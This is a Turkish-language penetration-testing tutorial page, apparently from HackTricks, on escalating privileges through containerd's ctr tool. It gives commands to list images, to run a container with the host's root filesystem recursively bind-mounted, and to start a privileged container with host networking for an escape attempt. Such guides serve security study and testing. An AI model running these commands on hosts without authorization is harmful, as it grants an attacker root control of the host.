# <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd (ctr) Ayrıcalık Yükseltme

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Temel bilgiler

**`containerd` ve `ctr` kapsayıcı yığınında nereye oturuyor, öğrenmek için şu bağlantıya gidin**:

{{#ref}}
container-security/runtimes-and-engines.md
{{#endref}}

## PE 1

Bir ana makinede, containerd ile birlikte gelen yerel CLI olan `ctr` komutunun bulunduğunu görürseniz:<sup>[[1]](#references)</sup>

```bash
which ctr
/usr/bin/ctr
```

containerd tarafından bilinen imajları listeleyebilirsiniz:<sup>[[2]](#references)</sup>

```bash
ctr image list
REF                                  TYPE                                                 DIGEST                                                                  SIZE      PLATFORMS   LABELS
registry:5000/alpine:latest application/vnd.docker.distribution.manifest.v2+json sha256:0565dfc4f13e1df6a2ba35e8ad549b7cb8ce6bccbc472ba69e3fe9326f186fe2 100.1 MiB linux/amd64 -
registry:5000/ubuntu:latest application/vnd.docker.distribution.manifest.v2+json sha256:ea80198bccd78360e4a36eb43f386134b837455dc5ad03236d97133f3ed3571a 302.8 MiB linux/amd64 -
```

Ardından **bu imajlardan birini çalıştırıp ana makinenin kök dizinini kapsayıcının kök dizinine özyinelemeli olarak bağlayın**:<sup>[[3]](#references)[[4]](#references)</sup>

```bash
ctr run --mount type=bind,src=/,dst=/,options=rbind -t registry:5000/ubuntu:latest ubuntu bash
```

## PE 2

Ayrıcalıklı modda bir kapsayıcı çalıştırıp kaçış olup olmadığını test edin.\
Ana makine ağını kullanan ayrıcalıklı bir kapsayıcıyı şöyle çalıştırabilirsiniz:<sup>[[5]](#references)[[6]](#references)</sup>

```bash
 ctr run --privileged --net-host -t registry:5000/modified-ubuntu:latest ubuntu bash
```

`--privileged`, sürece çağıranın etkin Linux yeteneklerini verir ve çeşitli yalıtım denetimlerini kaldırır; ancak kaçış, ortama bağlı olmaya devam eder. Kaçış olup olmadığını test etmek için sonraki sayfada belirtilen teknikleri kullanın:<sup>[[5]](#references)</sup>

{{#ref}}
container-security/
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [containerd'ı kullanmaya başlama](https://github.com/containerd/containerd/blob/main/docs/getting-started.md)
- [2] [ctr image komutunun uygulaması](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/images/images.go)
- [3] [ctr run komutunun uygulaması](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/run/run.go)
- [4] [Linux çekirdeği paylaşılan alt ağaç belgeleri](https://docs.kernel.org/filesystems/sharedsubtree.html)
- [5] [containerd OCI paketi: `WithPrivileged`](https://pkg.go.dev/github.com/containerd/containerd%40v1.7.33/oci)
- [6] [containerd `ctr` komut satırı seçenekleri](https://github.com/containerd/containerd/blob/main/cmd/ctr/commands/commands.go)

{{#include ../../banners/hacktricks-training.md}}
